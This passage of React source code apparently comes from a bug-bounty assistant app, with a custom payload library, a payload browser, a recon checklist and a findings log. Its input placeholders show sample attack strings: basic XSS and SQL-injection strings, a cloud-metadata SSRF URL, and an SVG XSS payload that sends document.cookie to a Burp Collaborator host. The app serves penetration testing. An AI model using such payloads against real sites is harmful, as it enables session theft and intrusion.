const PRESET_TAGS = ["xss","sqli","ssrf","idor","rce","auth","csrf","xxe","upload","info","bypass","custom"];
const TAG_COLORS = { xss:"#f59e0b", sqli:"#ef4444", ssrf:"#8b5cf6", idor:"#f97316", rce:"#dc2626", auth:"#ec4899", csrf:"#10b981", xxe:"#84cc16", upload:"#6366f1", info:"#06b6d4", bypass:"#a78bfa", custom:"#9ca3af" };

function CustomLibTab({ showToast }) {
  const [payloads, setPayloads] = useState(() => {
    try { return JSON.parse(localStorage.getItem(CUSTOM_LIB_KEY) || "[]"); } catch { return []; }
  });
  const [showForm, setShowForm] = useState(false);
  const [editId, setEditId] = useState(null);
  const [form, setForm] = useState({ title:"", payload:"", tags:[], notes:"", severity:"Medium" });
  const [search, setSearch] = useState("");
  const [filterTag, setFilterTag] = useState("all");
  const [sortBy, setSortBy] = useState("newest");
  const [copiedId, setCopiedId] = useState(null);
  const [expandedId, setExpandedId] = useState(null);
  const [importText, setImportText] = useState("");
  const [showImport, setShowImport] = useState(false);

  useEffect(() => { localStorage.setItem(CUSTOM_LIB_KEY, JSON.stringify(payloads)); }, [payloads]);

  const resetForm = () => { setForm({ title:"", payload:"", tags:[], notes:"", severity:"Medium" }); setEditId(null); };

  const savePayload = () => {
    if (!form.payload.trim()) return;
    if (editId !== null) {
      setPayloads(ps => ps.map(p => p.id === editId ? { ...p, ...form, updated: Date.now() } : p));
      showToast("Payload updated ✓");
    } else {
      setPayloads(ps => [{ ...form, id: Date.now(), created: Date.now(), useCount: 0 }, ...ps]);
      showToast("Payload saved to library! 🔥");
    }
    resetForm(); setShowForm(false);
  };

  const deletePayload = (id) => { setPayloads(ps => ps.filter(p => p.id !== id)); showToast("Deleted"); };

  const copyPayload = (p) => {
    navigator.clipboard.writeText(p.payload);
    setCopiedId(p.id);
    setPayloads(ps => ps.map(x => x.id === p.id ? { ...x, useCount: (x.useCount||0)+1, lastUsed: Date.now() } : x));
    showToast("Payload copied! 📋");
    setTimeout(() => setCopiedId(null), 1500);
  };

  const startEdit = (p) => {
    setForm({ title: p.title, payload: p.payload, tags: p.tags||[], notes: p.notes||"", severity: p.severity||"Medium" });
    setEditId(p.id); setShowForm(true); window.scrollTo(0,0);
  };

  const toggleTag = (tag) => setForm(f => ({ ...f, tags: f.tags.includes(tag) ? f.tags.filter(t=>t!==tag) : [...f.tags, tag] }));

  // Bulk import: one payload per line
  const importPayloads = () => {
    const lines = importText.split("\n").map(l=>l.trim()).filter(Boolean);
    if (!lines.length) return;
    const newOnes = lines.map(line => ({ payload: line, title: line.slice(0,48)+(line.length>48?"…":""), tags:[], notes:"", severity:"Medium", id: Date.now()+Math.random(), created: Date.now(), useCount: 0 }));
    setPayloads(ps => [...newOnes, ...ps]);
    setImportText(""); setShowImport(false);
    showToast(`Imported ${newOnes.length} payloads 🔥`);
  };

  const exportLib = () => {
    const content = payloads.map(p=>p.payload).join("\n");
    const blob = new Blob([content], { type:"text/plain" });
    const url = URL.createObjectURL(blob);
    const a = document.createElement("a"); a.href=url; a.download="0xhunt-custom-payloads.txt"; a.click();
    URL.revokeObjectURL(url);
    showToast("Library exported!");
  };

  const allTags = [...new Set(payloads.flatMap(p=>p.tags||[]))].filter(Boolean);

  const filtered = payloads
    .filter(p => {
      const q = search.toLowerCase();
      const matchSearch = !q || p.payload.toLowerCase().includes(q) || (p.title||"").toLowerCase().includes(q) || (p.notes||"").toLowerCase().includes(q) || (p.tags||[]).some(t=>t.includes(q));
      const matchTag = filterTag==="all" || (p.tags||[]).includes(filterTag);
      return matchSearch && matchTag;
    })
    .sort((a,b) => {
      if (sortBy==="newest") return (b.created||0)-(a.created||0);
      if (sortBy==="used") return (b.useCount||0)-(a.useCount||0);
      if (sortBy==="alpha") return (a.title||a.payload).localeCompare(b.title||b.payload);
      return 0;
    });

  const sevColor = s => ({Critical:"#dc2626",High:"#f97316",Medium:"#f59e0b",Low:"#06b6d4",Info:"#6b7280"}[s]||"#6b7280");

  return (
    <div>
      {/* Header */}
      <div style={{ display:"flex", justifyContent:"space-between", alignItems:"center", marginBottom:14 }}>
        <div>
          <div style={{ fontSize:14, fontWeight:700, color:"#f8fafc" }}>Custom Payload Library</div>
          <div style={{ fontSize:10, color:"#4b5563", marginTop:2 }}>{payloads.length} saved · {filtered.length} shown</div>
        </div>
        <div style={{ display:"flex", gap:6 }}>
          {payloads.length > 0 && <button onClick={exportLib} style={{ background:"none", border:"1px solid #374151", color:"#6b7280", borderRadius:6, padding:"5px 8px", fontSize:10, cursor:"pointer", fontFamily:"inherit" }}>📤</button>}
          <button onClick={()=>{ setShowImport(s=>!s); setShowForm(false); }} style={{ background:"none", border:"1px solid #374151", color:"#6b7280", borderRadius:6, padding:"5px 8px", fontSize:10, cursor:"pointer", fontFamily:"inherit" }}>📥 Import</button>
          <button onClick={()=>{ resetForm(); setShowForm(s=>!s); setShowImport(false); }} style={{ background:"linear-gradient(135deg,#f59e0b,#d97706)", color:"#000", border:"none", borderRadius:6, padding:"5px 10px", fontSize:11, fontWeight:700, cursor:"pointer", fontFamily:"inherit" }}>+ New</button>
        </div>
      </div>

      {/* Import panel */}
      {showImport && (
        <div style={{ background:"#161b22", border:"1px solid #f59e0b30", borderRadius:10, padding:14, marginBottom:14 }}>
          <div style={{ fontSize:10, color:"#f59e0b", letterSpacing:1, marginBottom:8 }}>// BULK IMPORT · ONE PAYLOAD PER LINE</div>
          <textarea value={importText} onChange={e=>setImportText(e.target.value)} placeholder={"<script>alert(1)</script>\n' OR 1=1--\nhttp://169.254.169.254/\n..."} rows={5} style={{ width:"100%", background:"#0d1117", border:"1px solid #374151", borderRadius:6, padding:"9px 12px", color:"#a3e635", fontSize:11, fontFamily:"inherit", boxSizing:"border-box", outline:"none", resize:"vertical" }} />
          <div style={{ display:"flex", gap:8, marginTop:10 }}>
            <button onClick={importPayloads} disabled={!importText.trim()} style={{ flex:1, background:importText.trim()?"linear-gradient(135deg,#f59e0b,#d97706)":"#1f2937", color:importText.trim()?"#000":"#4b5563", border:"none", borderRadius:6, padding:"10px", fontSize:12, fontWeight:700, cursor:importText.trim()?"pointer":"not-allowed", fontFamily:"inherit" }}>
              Import {importText.trim() ? `(${importText.split("\n").filter(l=>l.trim()).length} payloads)` : ""}
            </button>
            <button onClick={()=>setShowImport(false)} style={{ background:"none", border:"1px solid #374151", color:"#6b7280", borderRadius:6, padding:"10px 14px", cursor:"pointer", fontFamily:"inherit" }}>✕</button>
          </div>
        </div>
      )}

      {/* Add / Edit form */}
      {showForm && (
        <div style={{ background:"#161b22", border:"1px solid #f59e0b40", borderRadius:10, padding:14, marginBottom:14 }}>
          <div style={{ fontSize:10, color:"#f59e0b", letterSpacing:1, marginBottom:12 }}>{editId ? "// EDIT PAYLOAD" : "// NEW PAYLOAD"}</div>

          <div style={{ marginBottom:10 }}>
            <div style={{ fontSize:11, color:"#6b7280", marginBottom:4 }}>Label / Title</div>
            <input value={form.title} onChange={e=>setForm(f=>({...f,title:e.target.value}))} placeholder="e.g. Cloudflare XSS bypass via SVG" style={{ width:"100%", background:"#0d1117", border:"1px solid #374151", borderRadius:6, padding:"9px 12px", color:"#e2e8f0", fontSize:12, fontFamily:"inherit", boxSizing:"border-box", outline:"none" }} />
          </div>

          <div style={{ marginBottom:10 }}>
            <div style={{ fontSize:11, color:"#6b7280", marginBottom:4 }}>Payload *</div>
            <textarea value={form.payload} onChange={e=>setForm(f=>({...f,payload:e.target.value}))} placeholder={"<svg/onload=fetch(`//x.burpcollaborator.net/?c=`+document.cookie)>"} rows={4} style={{ width:"100%", background:"#0d1117", border:"1px solid #374151", borderRadius:6, padding:"9px 12px", color:"#a3e635", fontSize:12, fontFamily:"inherit", boxSizing:"border-box", outline:"none", resize:"vertical" }} />
          </div>

          <div style={{ marginBottom:10 }}>
            <div style={{ fontSize:11, color:"#6b7280", marginBottom:6 }}>Tags</div>
            <div style={{ display:"flex", flexWrap:"wrap", gap:5 }}>
              {PRESET_TAGS.map(t => (
                <button key={t} onClick={()=>toggleTag(t)} style={{ background:form.tags.includes(t)?(TAG_COLORS[t]||"#9ca3af")+"25":"#0d1117", border:`1px solid ${form.tags.includes(t)?(TAG_COLORS[t]||"#9ca3af"):"#374151"}`, color:form.tags.includes(t)?(TAG_COLORS[t]||"#9ca3af"):"#6b7280", borderRadius:4, padding:"3px 8px", fontSize:10, cursor:"pointer", fontFamily:"inherit" }}>{t}</button>
              ))}
            </div>
          </div>

          <div style={{ marginBottom:10 }}>
            <div style={{ fontSize:11, color:"#6b7280", marginBottom:4 }}>Severity</div>
            <div style={{ display:"flex", gap:5 }}>
              {["Critical","High","Medium","Low","Info"].map(s=>(
                <button key={s} onClick={()=>setForm(f=>({...f,severity:s}))} style={{ background:form.severity===s?sevColor(s)+"30":"#0d1117", border:`1px solid ${form.severity===s?sevColor(s):"#374151"}`, color:form.severity===s?sevColor(s):"#6b7280", borderRadius:4, padding:"4px 7px", fontSize:9, cursor:"pointer", fontFamily:"inherit" }}>{s}</button>
              ))}
            </div>
          </div>

          <div style={{ marginBottom:14 }}>
            <div style={{ fontSize:11, color:"#6b7280", marginBottom:4 }}>Notes / Context</div>
            <textarea value={form.notes} onChange={e=>setForm(f=>({...f,notes:e.target.value}))} placeholder="Where does it work? What does it bypass? Target tech?" rows={2} style={{ width:"100%", background:"#0d1117", border:"1px solid #374151", borderRadius:6, padding:"9px 12px", color:"#e2e8f0", fontSize:11, fontFamily:"inherit", boxSizing:"border-box", outline:"none", resize:"vertical" }} />
          </div>

          <div style={{ display:"flex", gap:8 }}>
            <button onClick={savePayload} disabled={!form.payload.trim()} style={{ flex:1, background:form.payload.trim()?"linear-gradient(135deg,#f59e0b,#d97706)":"#1f2937", color:form.payload.trim()?"#000":"#4b5563", border:"none", borderRadius:6, padding:"11px", fontSize:13, fontWeight:700, cursor:form.payload.trim()?"pointer":"not-allowed", fontFamily:"inherit" }}>
              {editId ? "✓ Update" : "🔥 Save to Library"}
            </button>
            <button onClick={()=>{ setShowForm(false); resetForm(); }} style={{ background:"none", border:"1px solid #374151", color:"#6b7280", borderRadius:6, padding:"11px 14px", cursor:"pointer", fontFamily:"inherit" }}>✕</button>
          </div>
        </div>
      )}

      {/* Empty state */}
      {payloads.length === 0 && !showForm && !showImport && (
        <div style={{ textAlign:"center", padding:"40px 20px", color:"#374151" }}>
          <div style={{ fontSize:48, marginBottom:12 }}>🔥</div>
          <div style={{ fontSize:14, color:"#6b7280", marginBottom:6 }}>Your library is empty</div>
          <div style={{ fontSize:11, color:"#374151", marginBottom:20 }}>Add custom payloads you've discovered, crafted, or want to reuse across hunts</div>
          <div style={{ display:"flex", gap:8, justifyContent:"center" }}>
            <button onClick={()=>{ resetForm(); setShowForm(true); }} style={{ background:"linear-gradient(135deg,#f59e0b,#d97706)", color:"#000", border:"none", borderRadius:7, padding:"10px 18px", fontSize:12, fontWeight:700, cursor:"pointer", fontFamily:"inherit" }}>+ Add First Payload</button>
            <button onClick={()=>setShowImport(true)} style={{ background:"none", border:"1px solid #374151", color:"#6b7280", borderRadius:7, padding:"10px 14px", fontSize:12, cursor:"pointer", fontFamily:"inherit" }}>📥 Import</button>
          </div>
        </div>
      )}

      {/* Search + filters */}
      {payloads.length > 0 && (
        <>
          <input value={search} onChange={e=>setSearch(e.target.value)} placeholder="🔍  Search payloads, tags, notes..." style={{ width:"100%", background:"#161b22", border:"1px solid #f59e0b30", borderRadius:8, padding:"9px 13px", color:"#e2e8f0", fontSize:12, fontFamily:"inherit", boxSizing:"border-box", outline:"none", marginBottom:8 }} />

          {/* Tag filter chips */}
          {allTags.length > 0 && (
            <div style={{ display:"flex", gap:5, marginBottom:8, overflowX:"auto", paddingBottom:2 }}>
              <button onClick={()=>setFilterTag("all")} style={{ background:filterTag==="all"?"#f59e0b20":"#161b22", border:`1px solid ${filterTag==="all"?"#f59e0b":"#374151"}`, color:filterTag==="all"?"#f59e0b":"#6b7280", borderRadius:5, padding:"3px 9px", fontSize:10, cursor:"pointer", fontFamily:"inherit", whiteSpace:"nowrap", flexShrink:0 }}>all</button>
              {allTags.map(t=>(
                <button key={t} onClick={()=>setFilterTag(t===filterTag?"all":t)} style={{ background:filterTag===t?(TAG_COLORS[t]||"#9ca3af")+"20":"#161b22", border:`1px solid ${filterTag===t?(TAG_COLORS[t]||"#9ca3af"):"#374151"}`, color:filterTag===t?(TAG_COLORS[t]||"#9ca3af"):"#6b7280", borderRadius:5, padding:"3px 9px", fontSize:10, cursor:"pointer", fontFamily:"inherit", whiteSpace:"nowrap", flexShrink:0 }}>{t}</button>
              ))}
            </div>
          )}

          {/* Sort */}
          <div style={{ display:"flex", gap:5, marginBottom:12, alignItems:"center" }}>
            <span style={{ fontSize:10, color:"#4b5563" }}>SORT:</span>
            {["newest","used","alpha"].map(s=>(
              <button key={s} onClick={()=>setSortBy(s)} style={{ background:sortBy===s?"#374151":"none", border:"1px solid #374151", color:sortBy===s?"#e2e8f0":"#4b5563", borderRadius:4, padding:"3px 8px", fontSize:10, cursor:"pointer", fontFamily:"inherit" }}>{s}</button>
            ))}
            <span style={{ marginLeft:"auto", fontSize:10, color:"#4b5563" }}>{filtered.length} results</span>
          </div>
        </>
      )}

      {/* Payload cards */}
      {filtered.map(p => {
        const isExpanded = expandedId === p.id;
        const isCopied = copiedId === p.id;
        return (
          <div key={p.id} style={{ background:"#161b22", border:`1px solid ${isCopied?"#f59e0b":"#1f2937"}`, borderLeft:`3px solid ${sevColor(p.severity)}`, borderRadius:10, padding:"12px 14px", marginBottom:8, transition:"border-color 0.2s" }}>
            {/* Title row */}
            <div style={{ display:"flex", justifyContent:"space-between", alignItems:"flex-start", marginBottom:6 }}>
              <div style={{ flex:1, marginRight:8 }}>
                <div style={{ fontSize:12, fontWeight:700, color:"#f8fafc" }}>{p.title || p.payload.slice(0,40)+"…"}</div>
                {p.useCount > 0 && <div style={{ fontSize:9, color:"#4b5563", marginTop:1 }}>Used {p.useCount}× {p.lastUsed ? `· ${new Date(p.lastUsed).toLocaleDateString()}` : ""}</div>}
              </div>
              <span style={{ background:sevColor(p.severity)+"20", color:sevColor(p.severity), borderRadius:4, padding:"2px 6px", fontSize:9, fontWeight:700, flexShrink:0 }}>{p.severity}</span>
            </div>

            {/* Payload preview */}
            <div style={{ background:"#0d1117", borderRadius:6, padding:"8px 10px", fontSize:11, color:"#a3e635", wordBreak:"break-all", lineHeight:1.5, marginBottom:8, maxHeight:isExpanded?"none":"52px", overflow:"hidden", cursor:"pointer" }} onClick={()=>setExpandedId(isExpanded?null:p.id)}>
              {p.payload}
            </div>
            {p.payload.length > 80 && (
              <button onClick={()=>setExpandedId(isExpanded?null:p.id)} style={{ background:"none", border:"none", color:"#4b5563", fontSize:9, cursor:"pointer", fontFamily:"inherit", padding:0, marginBottom:6 }}>{isExpanded?"▲ collapse":"▼ show full"}</button>
            )}

            {/* Tags */}
            {(p.tags||[]).length > 0 && (
              <div style={{ display:"flex", gap:4, flexWrap:"wrap", marginBottom:8 }}>
                {p.tags.map(t=><span key={t} style={{ background:(TAG_COLORS[t]||"#9ca3af")+"15", color:TAG_COLORS[t]||"#9ca3af", border:`1px solid ${(TAG_COLORS[t]||"#9ca3af")}30`, borderRadius:3, padding:"1px 6px", fontSize:9 }}>{t}</span>)}
              </div>
            )}

            {/* Notes preview */}
            {p.notes && <div style={{ fontSize:10, color:"#6b7280", marginBottom:8, fontStyle:"italic", lineHeight:1.4 }}>💡 {p.notes.slice(0,80)}{p.notes.length>80?"…":""}</div>}

            {/* Action row */}
            <div style={{ display:"flex", gap:6 }}>
              <button onClick={()=>copyPayload(p)} style={{ flex:2, background:isCopied?"#f59e0b20":"#0d1117", border:`1px solid ${isCopied?"#f59e0b":"#374151"}`, color:isCopied?"#f59e0b":"#9ca3af", borderRadius:5, padding:"7px 0", fontSize:11, fontWeight:isCopied?700:400, cursor:"pointer", fontFamily:"inherit" }}>{isCopied?"✓ Copied":"📋 Copy"}</button>
              <button onClick={()=>startEdit(p)} style={{ flex:1, background:"none", border:"1px solid #374151", color:"#6b7280", borderRadius:5, padding:"7px 0", fontSize:11, cursor:"pointer", fontFamily:"inherit" }}>✏️</button>
              <button onClick={()=>deletePayload(p.id)} style={{ flex:1, background:"none", border:"1px solid #374151", color:"#374151", borderRadius:5, padding:"7px 0", fontSize:11, cursor:"pointer", fontFamily:"inherit" }}>🗑</button>
            </div>
          </div>
        );
      })}

      {filtered.length === 0 && payloads.length > 0 && (
        <div style={{ textAlign:"center", padding:"30px", color:"#374151" }}>
          <div style={{ fontSize:32 }}>🔍</div>
          <div style={{ fontSize:13, marginTop:8 }}>No payloads match</div>
        </div>
      )}
    </div>
  );
}

// ── Main App ───────────────────────────────────────────────────────────────────
function ZeroXHuntMobile({ activeTab: tab, setActiveTab: setTab, onFindingsChange }) {
  const [currentProgram,setCurrentProgram]=useState(null);
  const [selectedVuln,setSelectedVuln]=useState(null);
  const [payloadIdx,setPayloadIdx]=useState(0);
  const [recon,setRecon]=useState(RECON_CHECKLIST.map(r=>({...r,done:false})));
  const [notes,setNotes]=useState(()=>localStorage.getItem(NOTES_KEY)||"");
  const [findings,setFindings]=useState(()=>{ try{return JSON.parse(localStorage.getItem(FINDINGS_KEY)||"[]")}catch{return []} });
  const [newFinding,setNewFinding]=useState({title:"",severity:"High",url:"",notes:""});
  const [showFindingForm,setShowFindingForm]=useState(false);
  const [copied,setCopied]=useState(false);
  const [toast,setToast]=useState(null);

  useEffect(()=>{localStorage.setItem(NOTES_KEY,notes);},[notes]);
  useEffect(()=>{localStorage.setItem(FINDINGS_KEY,JSON.stringify(findings));onFindingsChange?.(findings.length);},[findings]);

  const showToast=msg=>{setToast(msg);setTimeout(()=>setToast(null),2000);};
  const copyPayload=text=>{navigator.clipboard.writeText(text).then(()=>{setCopied(true);showToast("Copied!");setTimeout(()=>setCopied(false),1500);});};
  const addFinding=()=>{
    if(!newFinding.title)return;
    setFindings(f=>[{...newFinding,id:Date.now(),date:new Date().toLocaleDateString(),program:currentProgram?.name||"—"},...f]);
    setNewFinding({title:"",severity:"High",url:"",notes:""});
    setShowFindingForm(false); showToast("Finding logged! 🎯");
  };

  const payloads=selectedVuln?(PAYLOADS[selectedVuln.id]||[]):[];
  const currentPayload=payloads[payloadIdx%Math.max(payloads.length,1)]||"";

  const TABS=[
    {id:"programs",icon:"🎯",label:"Programs"},
    {id:"ai",icon:"🤖",label:"AI"},
    {id:"payloads",icon:"⚡",label:"Payloads"},
    {id:"recon",icon:"🔍",label:"Recon"},
    {id:"findings",icon:"🐛",label:"Findings"},
    {id:"cvss",icon:"📊",label:"CVSS"},
    {id:"library",icon:"🔥",label:"Library"},
    {id:"export",icon:"📤",label:"Export"},
    {id:"notes",icon:"📝",label:"Notes"},
  ];

  const TAB_COLOR={ai:"#6366f1",cvss:"#8b5cf6",export:"#10b981",library:"#f59e0b"};
  const activeColor=t=>TAB_COLOR[t]||"#00ff64";

  return (
    <div style={{ minHeight:"100vh", background:"#0a0a0f", color:"#e2e8f0", fontFamily:"'JetBrains Mono','Fira Code','Courier New',monospace", maxWidth:"100%" }}>
      <div style={{ position:"fixed", inset:0, pointerEvents:"none", zIndex:999, background:"repeating-linear-gradient(0deg,transparent,transparent 2px,rgba(0,255,100,0.012) 2px,rgba(0,255,100,0.012) 4px)" }} />
      {toast&&<div style={{ position:"fixed", top:16, left:"50%", transform:"translateX(-50%)", background:"#00ff64", color:"#000", padding:"8px 20px", borderRadius:6, fontWeight:700, fontSize:13, zIndex:1000, letterSpacing:1, boxShadow:"0 0 20px #00ff6480", whiteSpace:"nowrap" }}>{toast}</div>}

      {/* Content */}
      <div style={{ padding:"14px" }}>
        {tab==="programs"&&<ProgramsTab showToast={showToast} onSelectProgram={setCurrentProgram} setTab={setTab} setRecon={setRecon} />}
        {tab==="ai"&&<AITab showToast={showToast} currentProgram={currentProgram} />}
        {tab==="cvss"&&<CVSSTab showToast={showToast} findings={findings} setFindings={setFindings} currentProgram={currentProgram} />}
        {tab==="export"&&<ExportTab findings={findings} showToast={showToast} />}
        {tab==="library"&&<CustomLibTab showToast={showToast} />}

        {tab==="payloads"&&(
          <div>
            <div style={{ fontSize:11, color:"#4b5563", letterSpacing:2, marginBottom:12 }}>SELECT VULNERABILITY CLASS</div>
            <div style={{ display:"grid", gridTemplateColumns:"1fr 1fr", gap:8, marginBottom:14 }}>
              {VULN_TYPES.map(v=>(
                <div key={v.id} onClick={()=>{setSelectedVuln(v);setPayloadIdx(0);}} style={{ background:selectedVuln?.id===v.id?"#161b22":"#0d1117", border:`1px solid ${selectedVuln?.id===v.id?v.color:"#1f2937"}`, borderRadius:8, padding:"12px", cursor:"pointer", boxShadow:selectedVuln?.id===v.id?`0 0 12px ${v.color}30`:"none" }}>
                  <div style={{ fontSize:20, marginBottom:4 }}>{v.icon}</div>
                  <div style={{ fontSize:12, fontWeight:700, color:"#f8fafc" }}>{v.label}</div>
                  <div style={{ fontSize:10, color:getSeverityColor(v.severity), marginTop:2 }}>{v.severity}</div>
                </div>
              ))}
            </div>
            {selectedVuln&&(
              <div style={{ background:"#161b22", border:`1px solid ${selectedVuln.color}40`, borderRadius:10, padding:16 }}>
                <div style={{ display:"flex", justifyContent:"space-between", alignItems:"center", marginBottom:12 }}>
                  <span style={{ fontWeight:700, color:"#f8fafc" }}>{selectedVuln.icon} {selectedVuln.label}</span>
                  <span style={{ background:getSeverityColor(selectedVuln.severity)+"20", color:getSeverityColor(selectedVuln.severity), border:`1px solid ${getSeverityColor(selectedVuln.severity)}40`, borderRadius:4, padding:"2px 8px", fontSize:11 }}>{selectedVuln.severity}</span>
                </div>
                <div style={{ background:"#0d1117", borderRadius:8, padding:14, marginBottom:12, border:`1px solid ${selectedVuln.color}30` }}>
                  <div style={{ fontSize:11, color:"#4b5563", marginBottom:8 }}>PAYLOAD {payloadIdx%payloads.length+1}/{payloads.length}</div>
                  <div style={{ fontSize:13, color:"#a3e635", wordBreak:"break-all", lineHeight:1.6 }}>{currentPayload}</div>
                </div>
                <div style={{ display:"grid", gridTemplateColumns:"1fr 1fr 1fr", gap:8, marginBottom:14 }}>
                  <button onClick={()=>setPayloadIdx(i=>Math.max(0,i-1))} style={{ background:"#0d1117", border:"1px solid #374151", color:"#9ca3af", borderRadius:6, padding:"10px", fontSize:18, cursor:"pointer" }}>‹</button>
                  <button onClick={()=>copyPayload(currentPayload)} style={{ background:copied?"#00ff64":`linear-gradient(135deg,${selectedVuln.color},${selectedVuln.color}99)`, color:copied?"#000":"#fff", border:"none", borderRadius:6, padding:"10px", fontSize:12, fontWeight:700, cursor:"pointer", fontFamily:"inherit" }}>{copied?"✓":"📋 COPY"}</button>
                  <button onClick={()=>setPayloadIdx(i=>i+1)} style={{ background:"#0d1117", border:"1px solid #374151", color:"#9ca3af", borderRadius:6, padding:"10px", fontSize:18, cursor:"pointer" }}>›</button>
                </div>
                {payloads.map((p,i)=><div key={i} onClick={()=>{setPayloadIdx(i);copyPayload(p);}} style={{ background:i===payloadIdx%payloads.length?"#0d1117":"transparent", border:`1px solid ${i===payloadIdx%payloads.length?selectedVuln.color+"40":"#1f2937"}`, borderRadius:6, padding:"8px 12px", marginBottom:6, fontSize:11, color:"#9ca3af", cursor:"pointer", wordBreak:"break-all", lineHeight:1.5 }}>{p}</div>)}
              </div>
            )}
          </div>
        )}

        {tab==="recon"&&(
          <div>
            <div style={{ display:"flex", justifyContent:"space-between", alignItems:"center", marginBottom:14 }}>
              <div>
                <div style={{ fontSize:14, fontWeight:700, color:"#f8fafc" }}>Recon Checklist</div>
                {currentProgram&&<div style={{ fontSize:10, color:"#00ff64", marginTop:1 }}>📍 {currentProgram.name}</div>}
                <div style={{ fontSize:11, color:"#4b5563" }}>{recon.filter(r=>r.done).length}/{recon.length} done</div>
              </div>
              <button onClick={()=>setRecon(RECON_CHECKLIST.map(r=>({...r,done:false})))} style={{ background:"none", border:"1px solid #374151", color:"#6b7280", borderRadius:6, padding:"6px 10px", fontSize:11, cursor:"pointer", fontFamily:"inherit" }}>Reset</button>
            </div>
            <div style={{ background:"#161b22", borderRadius:4, height:4, marginBottom:14, overflow:"hidden" }}>
              <div style={{ height:"100%", background:"linear-gradient(90deg,#00ff64,#a3e635)", width:`${(recon.filter(r=>r.done).length/recon.length)*100}%`, transition:"width 0.3s", boxShadow:"0 0 8px #00ff6480" }} />
            </div>
            {recon.map((item,i)=>(
              <div key={i} onClick={()=>setRecon(r=>r.map((x,j)=>j===i?{...x,done:!x.done}:x))} style={{ background:item.done?"#0a1a0f":"#161b22", border:`1px solid ${item.done?"#00ff6030":"#1f2937"}`, borderRadius:8, padding:"12px 14px", marginBottom:8, cursor:"pointer", display:"flex", alignItems:"flex-start", gap:12 }}>
                <div style={{ width:20, height:20, borderRadius:4, flexShrink:0, marginTop:1, background:item.done?"#00ff64":"transparent", border:`2px solid ${item.done?"#00ff64":"#374151"}`, display:"flex", alignItems:"center", justifyContent:"center", fontSize:12 }}>{item.done&&"✓"}</div>
                <div>
                  <div style={{ fontSize:13, fontWeight:600, color:item.done?"#4b5563":"#f8fafc", textDecoration:item.done?"line-through":"none" }}>{item.step}</div>
                  <div style={{ fontSize:11, color:"#4b5563", marginTop:2 }}>🔧 {item.tools}</div>
                </div>
              </div>
            ))}
          </div>
        )}

        {tab==="findings"&&(
          <div>
            <div style={{ display:"flex", justifyContent:"space-between", alignItems:"center", marginBottom:14 }}>
              <div style={{ fontSize:14, fontWeight:700, color:"#f8fafc" }}>Findings <span style={{ color:"#00ff64" }}>({findings.length})</span></div>
              <button onClick={()=>setShowFindingForm(f=>!f)} style={{ background:"linear-gradient(135deg,#00ff64,#00cc50)", color:"#000", border:"none", borderRadius:6, padding:"8px 14px", fontSize:12, fontWeight:700, cursor:"pointer", fontFamily:"inherit" }}>+ Log</button>
            </div>
            {showFindingForm&&(
              <div style={{ background:"#161b22", border:"1px solid #00ff6440", borderRadius:10, padding:16, marginBottom:14 }}>
                <div style={{ fontSize:11, fontWeight:700, color:"#00ff64", marginBottom:12, letterSpacing:1 }}>NEW FINDING</div>
                {[["Title","title","text","Reflected XSS on /search"],["URL","url","url","https://target.com/path"]].map(([label,key,type,ph])=>(
                  <div key={key} style={{ marginBottom:10 }}><div style={{ fontSize:11, color:"#6b7280", marginBottom:4 }}>{label}</div><input type={type} value={newFinding[key]} onChange={e=>setNewFinding(f=>({...f,[key]:e.target.value}))} placeholder={ph} style={{ width:"100%", background:"#0d1117", border:"1px solid #374151", borderRadius:6, padding:"9px 12px", color:"#e2e8f0", fontSize:12, fontFamily:"inherit", boxSizing:"border-box", outline:"none" }} /></div>
                ))}
                <div style={{ marginBottom:10 }}>
                  <div style={{ fontSize:11, color:"#6b7280", marginBottom:4 }}>Severity</div>
                  <div style={{ display:"flex", gap:5, flexWrap:"wrap" }}>{["Critical","High","Medium","Low","Info"].map(s=><button key={s} onClick={()=>setNewFinding(f=>({...f,severity:s}))} style={{ background:newFinding.severity===s?getSeverityColor(s)+"30":"#0d1117", border:`1px solid ${newFinding.severity===s?getSeverityColor(s):"#374151"}`, color:newFinding.severity===s?getSeverityColor(s):"#6b7280", borderRadius:4, padding:"5px 8px", fontSize:10, cursor:"pointer", fontFamily:"inherit" }}>{s}</button>)}</div>
                </div>
                <div style={{ marginBottom:14 }}><div style={{ fontSize:11, color:"#6b7280", marginBottom:4 }}>PoC Notes</div><textarea value={newFinding.notes} onChange={e=>setNewFinding(f=>({...f,notes:e.target.value}))} placeholder={"1. Navigate to...\n2. Inject...\n3. Observe..."} rows={3} style={{ width:"100%", background:"#0d1117", border:"1px solid #374151", borderRadius:6, padding:"9px 12px", color:"#e2e8f0", fontSize:12, fontFamily:"inherit", boxSizing:"border-box", outline:"none", resize:"vertical" }} /></div>
                <div style={{ display:"flex", gap:8 }}>
                  <button onClick={addFinding} style={{ flex:1, background:"linear-gradient(135deg,#00ff64,#00cc50)", color:"#000", border:"none", borderRadius:6, padding:"11px", fontSize:13, fontWeight:700, cursor:"pointer", fontFamily:"inherit" }}>🎯 Log It</button>
                  <button onClick={()=>setShowFindingForm(false)} style={{ background:"none", border:"1px solid #374151", color:"#6b7280", borderRadius:6, padding:"11px 16px", cursor:"pointer", fontFamily:"inherit" }}>✕</button>
                </div>
              </div>
            )}
            {findings.length===0&&!showFindingForm&&<div style={{ textAlign:"center", padding:"40px 20px", color:"#374151" }}><div style={{ fontSize:48, marginBottom:12 }}>🔍</div><div>No findings yet. Get hunting!</div></div>}
            {findings.map(f=>(
              <div key={f.id} style={{ background:"#161b22", borderLeft:`3px solid ${getSeverityColor(f.severity)}`, borderRadius:8, padding:"12px 14px", marginBottom:10 }}>
                <div style={{ display:"flex", justifyContent:"space-between", alignItems:"flex-start" }}>
                  <div style={{ fontSize:13, fontWeight:700, color:"#f8fafc", flex:1, marginRight:8 }}>{f.title}</div>
                  <div style={{ display:"flex", flexDirection:"column", alignItems:"flex-end", gap:3, flexShrink:0 }}>
                    <span style={{ background:getSeverityColor(f.severity)+"20", color:getSeverityColor(f.severity), borderRadius:4, padding:"2px 7px", fontSize:10 }}>{f.severity}</span>
                    {f.cvss&&<span style={{ fontSize:10, color:getSeverityColor(f.severity), fontWeight:700 }}>CVSS {f.cvss}</span>}
                  </div>
                </div>
                {f.program&&<div style={{ fontSize:11, color:"#4b5563", marginTop:4 }}>📍 {f.program} · {f.date}</div>}
                {f.url&&<div style={{ fontSize:10, color:"#3b82f6", marginTop:4, wordBreak:"break-all" }}>{f.url}</div>}
                {f.notes&&<div style={{ fontSize:11, color:"#6b7280", marginTop:6, lineHeight:1.5, whiteSpace:"pre-line" }}>{f.notes}</div>}
